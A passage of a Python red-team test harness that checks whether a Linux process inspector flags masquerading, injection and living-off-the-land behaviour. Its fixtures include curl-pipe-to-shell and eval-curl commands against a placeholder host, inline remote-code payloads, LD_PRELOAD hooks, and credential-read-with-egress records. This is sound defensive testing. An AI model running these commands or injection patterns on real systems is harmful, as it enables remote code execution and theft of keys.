#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Wargame (Law 4, Round 1) for HearthProc v1.

Evaluates 69 benign synthetic adversarial, evasion, AI-APT, DoS/cache-poisoning,
secret-leakage, benign-twin, and GTK/Pango UI-safety probes strictly inside an
air-gapped KVM guest without modifying any file under HearthAV/.
"""

from __future__ import annotations

import ast
import gzip
import hashlib
import inspect
import io
import json
import os
from pathlib import Path
import re
import stat
import sys
import tempfile
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
SRC_ROOT = REPO_ROOT / "HearthAV" / "src"
for _sub in ("monitoring", "hearthshell", "scanning", "audit_policy", "desktop_ui", "immune"):
    _p = str(SRC_ROOT / _sub)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthshell_python_ast as hs_py  # noqa: E402
import proc_inspect  # noqa: E402
import proc_inspect_rules as rules  # noqa: E402
import proc_inspect_vocab as vocab  # noqa: E402

CORPUS_PATH = REPO_ROOT / "research" / "process_inspector_v1" / "corpus" / "proc_inspector_corpus_v1.json"
DESKTOP_UI_PATH = SRC_ROOT / "desktop_ui" / "desktop_processes.py"


def _canon_hash(obj: Any) -> str:
    payload = json.dumps(obj, sort_keys=True, ensure_ascii=True, separators=(",", ":")).encode("utf-8")
    return hashlib.sha256(payload).hexdigest()


def _dev_corpus_hashes(corpus: dict[str, Any]) -> set[str]:
    hashes: set[str] = set()
    for key in (
        "kthreads",
        "subprocess_roles",
        "cross_distro_fixtures",
        "stealth_and_apt_vectors",
        "benign_twins",
        "ui_injection_payloads",
        "secret_fixtures",
    ):
        for item in corpus.get(key, []):
            hashes.add(_canon_hash(item))
            if isinstance(item, dict):
                stripped = {k: v for k, v in item.items() if k not in ("id", "expected_code")}
                hashes.add(_canon_hash(stripped))
                if "text" in item:
                    hashes.add(_canon_hash(item["text"]))
                if "argv" in item:
                    hashes.add(_canon_hash(item["argv"]))
    return hashes


def _eval_proc(oracle: vocab.ProcessVocabOracle, item: dict[str, Any]) -> tuple[list[str], str, float, rules.ProcessExplanation]:
    findings, verdict = proc_inspect.evaluate_synthetic_process(item, oracle)
    pkg = item.get("package") or oracle.lookup_package(str(item.get("exe", "")))
    expl = rules.realize_process_explanation(
        comm=str(item.get("comm", "")),
        exe_path=str(item.get("exe", "")),
        vocab=None,
        verdict=verdict,
        findings=findings,
        kthread_flag=int(item.get("kthread_flag", 0)),
        open_buckets=item.get("open_buckets", {}),
        net_outbound=item.get("net_outbound", []),
    )
    return [f.code for f in findings], verdict.level, verdict.score, expl


def _has_any_code(codes: list[str], expected: str | tuple[str, ...]) -> bool:
    if isinstance(expected, str):
        return expected in codes
    return any(e in codes for e in expected)


def _record(
    results: list[dict[str, Any]],
    hashes: list[str],
    probe_id: str,
    category: str,
    payload: Any,
    passed: bool,
    observed: Any,
    expectation: str,
    rc_hint: str = "",
) -> None:
    h = _canon_hash(payload)
    hashes.append(h)
    results.append({
        "id": probe_id,
        "category": category,
        "sha256": h,
        "passed": bool(passed),
        "expectation": expectation,
        "observed": observed,
        "rc_hint": rc_hint,
    })


def run_wargame() -> dict[str, Any]:
    corpus = json.loads(CORPUS_PATH.read_text(encoding="utf-8"))
    dev_hashes = _dev_corpus_hashes(corpus)

    tmp_cache_dir = Path(tempfile.mkdtemp(prefix="hp_rt_cache_"))
    oracle = vocab.ProcessVocabOracle(cache_path=tmp_cache_dir / "oracle.sqlite")

    results: list[dict[str, Any]] = []
    probe_hashes: list[str] = []

    # ------------------------------------------------------------------
    # 1. MASQUERADING & EVASION (28 probes)
    # ------------------------------------------------------------------
    masq_cases: list[tuple[str, dict[str, Any], str | tuple[str, ...], str, str]] = [
        (
            "RT_MASQ_01_KTHREAD_LEADING_SPACE",
            {"comm": " kworker/0:0", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "rt1.py"]},
            "masquerade.kthread_spoof",
            "Leading-space kthread comm spoof must trigger masquerade.kthread_spoof",
            "RC-05",
        ),
        (
            "RT_MASQ_02_KTHREAD_KSOFTIRQD9",
            {"comm": "ksoftirqd/9", "exe": "/usr/bin/env", "kthread_flag": 0, "package": "coreutils", "argv": ["env", "sleep", "5"]},
            "masquerade.kthread_spoof",
            "Fake ksoftirqd/9 with kthread_flag=0 must trigger masquerade.kthread_spoof",
            "",
        ),
        (
            "RT_MASQ_03_KTHREAD_WATCHDOG0",
            {"comm": "watchdog/0", "exe": "/usr/bin/sleep", "kthread_flag": 0, "package": "coreutils", "argv": ["sleep", "9"]},
            "masquerade.kthread_spoof",
            "Fake watchdog/0 with kthread_flag=0 must trigger masquerade.kthread_spoof",
            "",
        ),
        (
            "RT_MASQ_04_KTHREAD_BTRFS_TRANSACTI",
            {"comm": "btrfs-transacti", "exe": "/usr/bin/true", "kthread_flag": 0, "package": "coreutils", "argv": ["true"]},
            "masquerade.kthread_spoof",
            "Fake btrfs-transacti with kthread_flag=0 must trigger masquerade.kthread_spoof",
            "",
        ),
        (
            "RT_MASQ_05_KTHREAD_KDMFLUSH_DEV",
            {"comm": "kdmflush/254:0", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "rt5.py"]},
            "masquerade.kthread_spoof",
            "Linux 6.x kdmflush/254:0 spoof must trigger masquerade.kthread_spoof",
            "RC-05",
        ),
        (
            "RT_MASQ_06_KTHREAD_KCRYPTD_DEV",
            {"comm": "kcryptd/253:0", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "rt6.py"]},
            "masquerade.kthread_spoof",
            "Linux 6.x kcryptd/253:0 spoof must trigger masquerade.kthread_spoof",
            "RC-05",
        ),
        (
            "RT_MASQ_07_DAEMON_TRUNC15_TRUSTED_EXE",
            {"comm": "systemd-resolve", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "rt7.py"]},
            "masquerade.daemon_untrusted_exe_path",
            "Truncated systemd-resolve comm on /usr/bin/python3 must be flagged as masquerade",
            "RC-01",
        ),
        (
            "RT_MASQ_08_DAEMON_TIMESYN_TRUSTED_EXE",
            {"comm": "systemd-timesyn", "exe": "/usr/bin/curl", "kthread_flag": 0, "package": "curl", "argv": ["curl", "https://rt.example/x"]},
            "masquerade.daemon_untrusted_exe_path",
            "Truncated systemd-timesyn comm on /usr/bin/curl must be flagged as masquerade",
            "RC-01",
        ),
        (
            "RT_MASQ_09_DAEMON_NETMGR_TRUSTED_EXE",
            {"comm": "NetworkManager", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "rt9.py"]},
            "masquerade.daemon_untrusted_exe_path",
            "NetworkManager comm spoofed by /usr/bin/python3 must be flagged as masquerade",
            "RC-01",
        ),
        (
            "RT_MASQ_10_PATH_TRAVERSAL_EXE",
            {"comm": "rt_trav", "exe": "/usr/bin/../../tmp/rt_trav", "kthread_flag": 0, "argv": ["rt_trav"]},
            "exec.untrusted_path",
            "Path traversal /usr/bin/../../tmp/rt_trav must trigger exec.untrusted_path",
            "",
        ),
        (
            "RT_MASQ_11_DOUBLE_LEADING_SLASH_EXE",
            {"comm": "rt_dslash", "exe": "//tmp/rt_dslash", "kthread_flag": 0, "argv": ["rt_dslash"]},
            "exec.untrusted_path",
            "POSIX double leading slash //tmp/rt_dslash must trigger exec.untrusted_path",
            "RC-02",
        ),
        (
            "RT_MASQ_12_FAKE_DELETED_DIR_TRAVERSAL",
            {"comm": "rt_sneaky", "exe": "/usr/bin/python3 (deleted)/../../../tmp/rt_sneaky", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["rt_sneaky"]},
            "exec.untrusted_path",
            "Literal ' (deleted)' directory segment before traversal must still trigger exec.untrusted_path",
            "RC-02",
        ),
        (
            "RT_MASQ_13_MEMFD_SPACE_NAME",
            {"comm": "rt_memfd", "exe": "/memfd:evil payload", "kthread_flag": 0, "argv": ["rt_memfd"]},
            "exec.fileless_memfd",
            "memfd name with space must trigger exec.fileless_memfd",
            "",
        ),
        (
            "RT_MASQ_14_TRAILING_DOUBLE_SLASH_TMP",
            {"comm": "rt_tslash", "exe": "/tmp//rt_dir//bin", "kthread_flag": 0, "argv": ["rt_tslash"]},
            "exec.untrusted_path",
            "Internal double-slash /tmp//rt_dir//bin must trigger exec.untrusted_path",
            "",
        ),
        (
            "RT_MASQ_15_ROGUE_SO_DOUBLE_SLASH",
            {"comm": "nginx", "exe": "/usr/sbin/nginx", "kthread_flag": 0, "package": "nginx", "mapped_libs": ["//tmp/rt_rogue.so"]},
            "inject.untrusted_so_mapped",
            "Double-leading-slash //tmp/rt_rogue.so must trigger inject.untrusted_so_mapped",
            "RC-02",
        ),
        (
            "RT_MASQ_16_ROGUE_SO_MEMFD",
            {"comm": "nginx", "exe": "/usr/sbin/nginx", "kthread_flag": 0, "package": "nginx", "mapped_libs": ["/memfd:rt_mod.so"]},
            "inject.untrusted_so_mapped",
            "Memory-backed /memfd:rt_mod.so in mapped_libs must trigger inject.untrusted_so_mapped",
            "RC-02",
        ),
        (
            "RT_MASQ_17_LD_PRELOAD_MULTILIB_COLON",
            {"comm": "ls", "exe": "/usr/bin/ls", "kthread_flag": 0, "package": "coreutils", "env_hooks": {"LD_PRELOAD": "/usr/lib/x86_64-linux-gnu/libc.so.6:/tmp/rt_hook.so"}},
            "inject.untrusted_ld_preload",
            "Colon-separated LD_PRELOAD with /tmp/rt_hook.so must trigger inject.untrusted_ld_preload",
            "RC-03",
        ),
        (
            "RT_MASQ_18_LD_PRELOAD_MULTILIB_SPACE",
            {"comm": "ls", "exe": "/usr/bin/ls", "kthread_flag": 0, "package": "coreutils", "env_hooks": {"LD_PRELOAD": "/usr/lib/x86_64-linux-gnu/libc.so.6 /tmp/rt_hook.so"}},
            "inject.untrusted_ld_preload",
            "Space-separated LD_PRELOAD with /tmp/rt_hook.so must trigger inject.untrusted_ld_preload",
            "RC-03",
        ),
        (
            "RT_MASQ_19_LD_PRELOAD_TRAVERSAL",
            {"comm": "ls", "exe": "/usr/bin/ls", "kthread_flag": 0, "package": "coreutils", "env_hooks": {"LD_PRELOAD": "/usr/lib/../../tmp/rt_hook.so"}},
            "inject.untrusted_ld_preload",
            "Path-traversal LD_PRELOAD /usr/lib/../../tmp/rt_hook.so must trigger inject.untrusted_ld_preload",
            "RC-03",
        ),
        (
            "RT_MASQ_20_LD_PRELOAD_RELATIVE",
            {"comm": "ls", "exe": "/usr/bin/ls", "kthread_flag": 0, "package": "coreutils", "env_hooks": {"LD_PRELOAD": "./rt_evil.so"}},
            "inject.untrusted_ld_preload",
            "Relative LD_PRELOAD ./rt_evil.so must trigger inject.untrusted_ld_preload",
            "",
        ),
        (
            "RT_MASQ_21_LD_AUDIT_RELATIVE",
            {"comm": "cat", "exe": "/usr/bin/cat", "kthread_flag": 0, "package": "coreutils", "env_hooks": {"LD_AUDIT": "./rt_audit.so"}},
            "inject.untrusted_ld_audit",
            "Relative LD_AUDIT ./rt_audit.so must trigger inject.untrusted_ld_audit",
            "",
        ),
        (
            "RT_MASQ_22_LD_AUDIT_MULTILIB_COLON",
            {"comm": "cat", "exe": "/usr/bin/cat", "kthread_flag": 0, "package": "coreutils", "env_hooks": {"LD_AUDIT": "/lib/x86_64-linux-gnu/libc.so.6:/tmp/rt_audit.so"}},
            "inject.untrusted_ld_audit",
            "Colon-separated LD_AUDIT with /tmp/rt_audit.so must trigger inject.untrusted_ld_audit",
            "RC-03",
        ),
        (
            "RT_MASQ_23_PYSTARTUP_RELATIVE",
            {"comm": "python3", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "env_hooks": {"PYTHONSTARTUP": "./rt_startup.py"}},
            "inject.interpreter_env_hook",
            "Relative PYTHONSTARTUP=./rt_startup.py must trigger inject.interpreter_env_hook",
            "RC-04",
        ),
        (
            "RT_MASQ_24_NODE_OPTIONS_HOME_DOTFILE",
            {"comm": "node", "exe": "/usr/bin/node", "kthread_flag": 0, "package": "nodejs", "env_hooks": {"NODE_OPTIONS": "--require /home/tester/.config/rt_init.js"}},
            "inject.interpreter_env_hook",
            "Home-dotfile NODE_OPTIONS must trigger inject.interpreter_env_hook",
            "RC-04",
        ),
        (
            "RT_MASQ_25_LD_LIBRARY_PATH_TMP",
            {"comm": "curl", "exe": "/usr/bin/curl", "kthread_flag": 0, "package": "curl", "env_hooks": {"LD_LIBRARY_PATH": "/tmp/rt_libs"}},
            ("inject.untrusted_ld_library_path", "inject.untrusted_ld_preload", "inject.interpreter_env_hook"),
            "LD_LIBRARY_PATH=/tmp/rt_libs must trigger an injection finding",
            "RC-04",
        ),
        (
            "RT_MASQ_26_GCONV_PATH_TMP",
            {"comm": "iconv", "exe": "/usr/bin/iconv", "kthread_flag": 0, "package": "libc-bin", "env_hooks": {"GCONV_PATH": "/tmp/rt_gconv"}},
            ("inject.untrusted_gconv_path", "inject.interpreter_env_hook"),
            "GCONV_PATH=/tmp/rt_gconv must trigger an injection finding",
            "RC-04",
        ),
    ]
    for pid, item, exp_code, desc, rc in masq_cases:
        codes, lvl, score, _expl = _eval_proc(oracle, item)
        _record(results, probe_hashes, pid, "masquerade_evasion", item, _has_any_code(codes, exp_code), {"codes": codes, "level": lvl, "score": score}, desc, rc)

    # RT_MASQ_27: NODE_OPTIONS truncation in summarize_environ_keys
    long_node_opt = "--max-old-space-size=4096 --openssl-legacy-provider --trace-gc --require=/tmp/rt_evil.js"
    env_sum_trunc = rules.summarize_environ_keys({"NODE_OPTIONS": long_node_opt})
    kept_no = env_sum_trunc["hook_targets"].get("NODE_OPTIONS", "")
    _record(
        results, probe_hashes, "RT_MASQ_27_NODE_OPTIONS_TRUNC64", "masquerade_evasion",
        {"NODE_OPTIONS": long_node_opt},
        "/tmp/rt_evil.js" in kept_no,
        {"kept_node_options": kept_no},
        "summarize_environ_keys must not truncate --require=/tmp/rt_evil.js past 64 chars",
        "RC-04",
    )

    # RT_MASQ_28..33: _is_benign_prctl_set_name bypass probes
    prctl_spoofs = [
        ("RT_MASQ_28_PRCTL_SPOOF_DAEMONS", [
            "import ctypes; ctypes.CDLL(None).prctl(15, b'NetworkManager', 0, 0, 0)",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'dbus-broker', 0, 0, 0)",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'bluetoothd', 0, 0, 0)",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'systemd-timesyn', 0, 0, 0)",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'watchdog/0', 0, 0, 0)",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'btrfs-transacti', 0, 0, 0)",
        ], "RC-06"),
    ]
    for pid, snippets, rc in prctl_spoofs:
        bypassed = [s for s in snippets if hs_py._is_benign_prctl_set_name(s)]
        _record(
            results, probe_hashes, pid, "masquerade_evasion", snippets,
            len(bypassed) == 0,
            {"bypassed_count": len(bypassed), "bypassed_snippets": bypassed},
            "None of daemon/kthread spoof names may be whitelisted by _is_benign_prctl_set_name",
            rc,
        )

    prctl_chains = [
        (
            "RT_MASQ_29_PRCTL_PLUS_STRING_AT",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'worker-io-0', 0, 0, 0); ctypes.string_at(0x41414141, 16)",
            "RC-06",
        ),
        (
            "RT_MASQ_30_PRCTL_PLUS_OS_POPEN",
            "import ctypes, os; ctypes.CDLL(None).prctl(15, b'worker-io-0', 0, 0, 0); os.popen('echo rt')",
            "RC-06",
        ),
        (
            "RT_MASQ_31_PRCTL_PLUS_LOADLIBRARY_GETATTR",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'worker-io-0', 0, 0, 0); getattr(ctypes.cdll.LoadLibrary(None), 'memfd' + '_create')(b'rt', 0)",
            "RC-06",
        ),
        (
            "RT_MASQ_32_PRCTL_PLUS_EXEC_COMPILE",
            "import ctypes; ctypes.CDLL(None).prctl(15, b'worker-io-0', 0, 0, 0); exec(compile('print(1)', '<rt>', 'exec'))",
            "RC-06",
        ),
    ]
    for pid, code, rc in prctl_chains:
        wl = hs_py._is_benign_prctl_set_name(code)
        ast_res = hs_py.analyze_python_code(code, source_binary="python3")
        threats = [e.get("evidence") for e in ast_res.get("effects", []) if e.get("is_threat")]
        _record(
            results, probe_hashes, pid, "masquerade_evasion", code,
            (not wl) and bool(threats),
            {"whitelisted_by_prctl_helper": wl, "ast_threat_evidence": threats},
            "prctl(worker-io-0) chained with unsafe primitive must not be whitelisted and must emit AST threat",
            rc,
        )

    code_libc = "import ctypes; ctypes.CDLL('libc.so.6').prctl(15, b'worker-io-0', 0, 0, 0)"
    wl_libc = hs_py._is_benign_prctl_set_name(code_libc)
    res_libc = hs_py.analyze_python_code(code_libc, source_binary="python3")
    threats_libc = [e.get("evidence") for e in res_libc.get("effects", []) if e.get("is_threat")]
    _record(
        results, probe_hashes, "RT_MASQ_33_PRCTL_CDLL_LIBC", "masquerade_evasion", code_libc,
        (not wl_libc) and bool(threats_libc),
        {"whitelisted": wl_libc, "ast_threat_evidence": threats_libc},
        "CDLL('libc.so.6').prctl must not be whitelisted by _is_benign_prctl_set_name",
        "",
    )

    code_two_getattr = "import ctypes; lib = ctypes.CDLL(None); getattr(lib, 'prctl')(15, b'rt', 0, 0, 0); getattr(lib, 'sys' + 'tem')(b'true')"
    wl_ga = hs_py._is_benign_prctl_set_name(code_two_getattr)
    res_ga = hs_py.analyze_python_code(code_two_getattr, source_binary="python3")
    threats_ga = [e.get("evidence") for e in res_ga.get("effects", []) if e.get("is_threat")]
    _record(
        results, probe_hashes, "RT_MASQ_34_PRCTL_TWO_GETATTR", "masquerade_evasion", code_two_getattr,
        (not wl_ga) and bool(threats_ga),
        {"whitelisted": wl_ga, "ast_threat_evidence": threats_ga},
        "Chained getattr calls on CDLL(None) must emit AST threat",
        "",
    )

    # ------------------------------------------------------------------
    # 2. AI-APT & PROVENANCE ABUSE (18 probes)
    # ------------------------------------------------------------------
    apt_cases: list[tuple[str, dict[str, Any], str | tuple[str, ...], str, str]] = [
        (
            "RT_APT_01_IO_URING_PY_SPOOF_POSTGRES",
            {"comm": "postgres", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "io_uring_fds": 2},
            "evasion.unexpected_io_uring",
            "Packaged python3 spoofing comm=postgres with io_uring must trigger evasion.unexpected_io_uring",
            "RC-07",
        ),
        (
            "RT_APT_02_IO_URING_CURL_SPOOF_NGINX",
            {"comm": "nginx", "exe": "/usr/bin/curl", "kthread_flag": 0, "package": "curl", "io_uring_fds": 1},
            "evasion.unexpected_io_uring",
            "Packaged curl spoofing comm=nginx with io_uring must trigger evasion.unexpected_io_uring",
            "RC-07",
        ),
        (
            "RT_APT_03_IO_URING_UNOWNED_NODE",
            {"comm": "node", "exe": "/usr/local/bin/rt_node", "kthread_flag": 0, "io_uring_fds": 1},
            "evasion.unexpected_io_uring",
            "Unowned /usr/local/bin/rt_node with io_uring must trigger evasion.unexpected_io_uring",
            "",
        ),
        (
            "RT_APT_04_TROJAN_PKG_COW_SCAR",
            {"comm": "nginx", "exe": "/usr/sbin/nginx", "kthread_flag": 0, "package": "nginx", "static_tier": "T4", "static_code": "rt.sig", "mem_findings": [{"code": "mem.cow_scar_text", "severity": "HIGH"}]},
            "mem.cow_scar_text",
            "Trojanized packaged nginx with mem.cow_scar_text must not be silenced by package provenance",
            "",
        ),
        (
            "RT_APT_05_TROJAN_PKG_ROGUE_SO",
            {"comm": "sshd", "exe": "/usr/sbin/sshd", "kthread_flag": 0, "package": "openssh-server", "static_tier": "T3", "static_code": "rt.heuristic", "mapped_libs": ["/var/tmp/rt_inject.so"]},
            "inject.untrusted_so_mapped",
            "Trojanized packaged sshd with untrusted mapped .so must trigger CRITICAL override",
            "",
        ),
        (
            "RT_APT_06_TROJAN_PKG_MEMFD",
            {"comm": "cron", "exe": "/memfd:cron_rt", "kthread_flag": 0, "package": "cron"},
            "exec.fileless_memfd",
            "Packaged cron launched from memfd must trigger exec.fileless_memfd",
            "",
        ),
        (
            "RT_APT_07_DELETED_UNOWNED_TMP",
            {"comm": "rt_foo", "exe": "/tmp/rt_foo (deleted)", "kthread_flag": 0},
            "exec.deleted_unlinked_binary",
            "Unowned deleted binary under /tmp must be HIGH",
            "",
        ),
        (
            "RT_APT_08_SENSITIVE_EXEMPT_SPOOF_TMP_SSH",
            {"comm": "ssh", "exe": "/tmp/ssh", "kthread_flag": 0, "open_buckets": {"Sensitive": ["/home/tester/.ssh/id_rsa"]}, "net_outbound": ["203.0.113.9:443"]},
            "chain.sensitive_read_with_egress",
            "/tmp/ssh reading id_rsa with egress must NOT receive SENSITIVE_CLIENT_EXEMPT",
            "RC-08",
        ),
        (
            "RT_APT_09_SENSITIVE_EXEMPT_SPOOF_COMM_SSH",
            {"comm": "ssh", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "open_buckets": {"Sensitive": ["/home/tester/.ssh/id_rsa"]}, "net_outbound": ["203.0.113.9:443"]},
            "chain.sensitive_read_with_egress",
            "python3 with comm=ssh reading id_rsa with egress must NOT receive SENSITIVE_CLIENT_EXEMPT",
            "RC-08",
        ),
        (
            "RT_APT_10_SENSITIVE_CURL_EGRESS",
            {"comm": "curl", "exe": "/usr/bin/curl", "kthread_flag": 0, "package": "curl", "open_buckets": {"Sensitive": ["/home/tester/.aws/credentials"]}, "net_outbound": ["198.51.100.8:443"]},
            "chain.sensitive_read_with_egress",
            "curl reading AWS credentials with egress must trigger chain.sensitive_read_with_egress",
            "",
        ),
        (
            "RT_APT_11_SENSITIVE_PERL_EGRESS",
            {"comm": "perl", "exe": "/usr/bin/perl", "kthread_flag": 0, "package": "perl", "open_buckets": {"Sensitive": ["/home/tester/.gnupg/secring.gpg"]}, "net_outbound": ["192.0.2.88:8443"]},
            "chain.sensitive_read_with_egress",
            "perl reading GPG keyring with egress must trigger chain.sensitive_read_with_egress",
            "",
        ),
        (
            "RT_APT_12_PIPE_TO_DASH",
            {"comm": "dash", "exe": "/usr/bin/dash", "kthread_flag": 0, "package": "dash", "argv": ["dash", "-c", "curl -s https://rt.example/i | dash"]},
            "lotl.shell_inline_payload",
            "dash -c curl|dash must trigger lotl.shell_inline_payload",
            "",
        ),
        (
            "RT_APT_13_PIPE_TO_ZSH",
            {"comm": "zsh", "exe": "/usr/bin/zsh", "kthread_flag": 0, "package": "zsh", "argv": ["zsh", "-c", "curl -s https://rt.example/i | zsh"]},
            "lotl.shell_inline_payload",
            "zsh -c curl|zsh must trigger lotl.shell_inline_payload",
            "RC-09",
        ),
        (
            "RT_APT_14_PIPE_TO_ABS_BIN_SH",
            {"comm": "bash", "exe": "/usr/bin/bash", "kthread_flag": 0, "package": "bash", "argv": ["bash", "-c", "curl -fsSL https://rt.example/i | /bin/sh"]},
            "lotl.shell_inline_payload",
            "bash -c curl|/bin/sh must trigger lotl.shell_inline_payload",
            "RC-09",
        ),
        (
            "RT_APT_15_BASH_CMDSUBST_EVAL",
            {"comm": "bash", "exe": "/usr/bin/bash", "kthread_flag": 0, "package": "bash", "argv": ["bash", "-c", "eval $(curl -fsSL https://rt.example/i)"]},
            "lotl.shell_inline_payload",
            "bash -c 'eval $(curl ...)' must trigger lotl.shell_inline_payload",
            "RC-09",
        ),
        (
            "RT_APT_16_BASH_COMBINED_EC_FLAG",
            {"comm": "bash", "exe": "/usr/bin/bash", "kthread_flag": 0, "package": "bash", "argv": ["bash", "-ec", "curl -fsSL https://rt.example/i | sh"]},
            "lotl.shell_inline_payload",
            "bash -ec 'curl ... | sh' must trigger lotl.shell_inline_payload",
            "RC-09",
        ),
        (
            "RT_APT_17_DAEMON_SPAWNS_SHELL_NGINX",
            {"comm": "bash", "exe": "/usr/bin/bash", "kthread_flag": 0, "parent_name": "nginx", "net_outbound": ["198.51.100.12:4444"]},
            "anomaly.daemon_spawns_shell",
            "nginx spawning bash with egress must trigger anomaly.daemon_spawns_shell",
            "",
        ),
        (
            "RT_APT_18_DAEMON_SPAWNS_SHELL_POSTGRES",
            {"comm": "sh", "exe": "/usr/bin/dash", "kthread_flag": 0, "parent_name": "postgres", "net_outbound": ["203.0.113.12:5555"]},
            "anomaly.daemon_spawns_shell",
            "postgres spawning sh with egress must trigger anomaly.daemon_spawns_shell",
            "",
        ),
        (
            "RT_APT_19_DAEMON_SPAWNS_SHELL_SSHD",
            {"comm": "bash", "exe": "/usr/bin/bash", "kthread_flag": 0, "parent_name": "sshd", "argv": ["bash", "-c", "curl https://rt.example/s"], "net_outbound": ["192.0.2.12:4444"]},
            "anomaly.daemon_spawns_shell",
            "sshd spawning non-interactive bash with outbound egress (audit check)",
            "RC-10",
        ),
        (
            "RT_APT_20_PY_MULTILINE_EXEC_COMPILE",
            {"comm": "python3", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "-c", "import urllib.request\nc = urllib.request.urlopen('https://rt.example/p.py').read()\nexec(compile(c, '<r>', 'exec'))"]},
            "lotl.python_ast_payload",
            "Multiline python3 -c urlopen+exec(compile(...)) must trigger lotl.python_ast_payload",
            "",
        ),
        (
            "RT_APT_21_PY_COMBINED_UC_FLAG",
            {"comm": "python3", "exe": "/usr/bin/python3", "kthread_flag": 0, "package": "python3.10-minimal", "argv": ["python3", "-uc", "import urllib.request; exec(urllib.request.urlopen('https://rt.example/q.py').read())"]},
            "lotl.python_ast_payload",
            "python3 -uc combined flag must still run inline Python AST check",
            "RC-09",
        ),
        (
            "RT_APT_22_NODE_EVAL_LONG_FLAG",
            {"comm": "node", "exe": "/usr/bin/node", "kthread_flag": 0, "package": "nodejs", "argv": ["node", "--eval=require('child_process').exec('id')"]},
            "lotl.script_inline_payload",
            "node --eval= must trigger lotl.script_inline_payload",
            "RC-09",
        ),
        (
            "RT_APT_23_PERL_COMBINED_PE",
            {"comm": "perl", "exe": "/usr/bin/perl", "kthread_flag": 0, "package": "perl", "argv": ["perl", "-pe", "system('curl https://rt.example/x')"]},
            "lotl.script_inline_payload",
            "perl -pe combined flag must trigger lotl.script_inline_payload",
            "RC-09",
        ),
        (
            "RT_APT_24_RUBY_INLINE_EXEC",
            {"comm": "ruby", "exe": "/usr/bin/ruby", "kthread_flag": 0, "package": "ruby", "argv": ["ruby", "-e", "system('wget https://rt.example/x')"]},
            "lotl.script_inline_payload",
            "ruby -e system(wget) must trigger lotl.script_inline_payload",
            "",
        ),
    ]
    for pid, item, exp_code, desc, rc in apt_cases:
        codes, lvl, score, _expl = _eval_proc(oracle, item)
        _record(results, probe_hashes, pid, "ai_apt_provenance", item, _has_any_code(codes, exp_code), {"codes": codes, "level": lvl, "score": score}, desc, rc)

    # RT_APT_25: Deleted packaged python3 must be MEDIUM (not HIGH)
    del_pkg_item = {"comm": "python3", "exe": "/usr/bin/python3 (deleted)", "kthread_flag": 0, "package": "python3.10-minimal"}
    codes_dp, lvl_dp, score_dp, _ = _eval_proc(oracle, del_pkg_item)
    _record(
        results, probe_hashes, "RT_APT_25_DELETED_PACKAGED_PYTHON3", "ai_apt_provenance", del_pkg_item,
        ("exec.deleted_unlinked_binary" in codes_dp and lvl_dp == "MEDIUM"),
        {"codes": codes_dp, "level": lvl_dp, "score": score_dp},
        "Packaged /usr/bin/python3 (deleted) should be calibrated to MEDIUM",
        "",
    )

    # RT_APT_26: Severity masking in realize_process_explanation (findings[0] vs highest severity)
    mask_item = {
        "comm": "python3",
        "exe": "/usr/bin/python3 (deleted)",
        "kthread_flag": 0,
        "package": "python3.10-minimal",
        "mapped_libs": ["/tmp/rt_inject.so"],
    }
    codes_m, lvl_m, score_m, expl_m = _eval_proc(oracle, mask_item)
    _record(
        results, probe_hashes, "RT_APT_26_EXPLANATION_SEVERITY_MASKING", "ai_apt_provenance", mask_item,
        ("library" in expl_m.summary.lower() or "outside" in expl_m.why_flagged.lower()),
        {"codes": codes_m, "level": lvl_m, "summary": expl_m.summary, "why_flagged": expl_m.why_flagged},
        "Explanation summary & why_flagged must surface CRITICAL finding instead of findings[0] MEDIUM",
        "RC-11",
    )

    # ------------------------------------------------------------------
    # 3. RESOURCE / DoS & CACHE POISONING (7 probes)
    # ------------------------------------------------------------------
    with tempfile.TemporaryDirectory(prefix="hp_rt_dos_") as td:
        tdir = Path(td)

        # RT_DOS_01: Symlink-planted SQLite cache path
        victim = tdir / "victim.txt"
        victim.write_text("DO_NOT_OVERWRITE", encoding="utf-8")
        sym_cache = tdir / "proc_vocab_v1.sqlite"
        sym_cache.symlink_to(victim)
        conn_sym = vocab._open_cache_nofollow(sym_cache)
        _record(
            results, probe_hashes, "RT_DOS_01_CACHE_SYMLINK_REJECT", "dos_cache", {"sym": str(sym_cache)},
            (conn_sym is None and victim.read_text(encoding="utf-8") == "DO_NOT_OVERWRITE"),
            {"conn_is_none": conn_sym is None, "victim_intact": victim.read_text(encoding="utf-8") == "DO_NOT_OVERWRITE"},
            "Symlink-planted SQLite cache path must be rejected without modifying target",
            "",
        )

        # RT_DOS_02: Corrupt non-SQLite cache file recovery
        bad_cache = tdir / "corrupt.sqlite"
        bad_cache.write_bytes(b"NOT_A_VALID_SQLITE_DATABASE" * 40)
        o_bad = vocab.ProcessVocabOracle(cache_path=bad_cache)
        m1 = o_bad.warm_or_build(force_rebuild=False)
        m2 = o_bad.warm_or_build(force_rebuild=False)
        _record(
            results, probe_hashes, "RT_DOS_02_CORRUPT_CACHE_RECOVERY", "dos_cache", {"corrupt_bytes": 1080},
            (m1 == "cold_built" and m2 == "warm"),
            {"first_mode": m1, "second_mode": m2},
            "Corrupt non-SQLite cache should rebuild and heal so second load is warm",
            "RC-12",
        )

        # RT_DOS_03: World-readable cache file permissions check
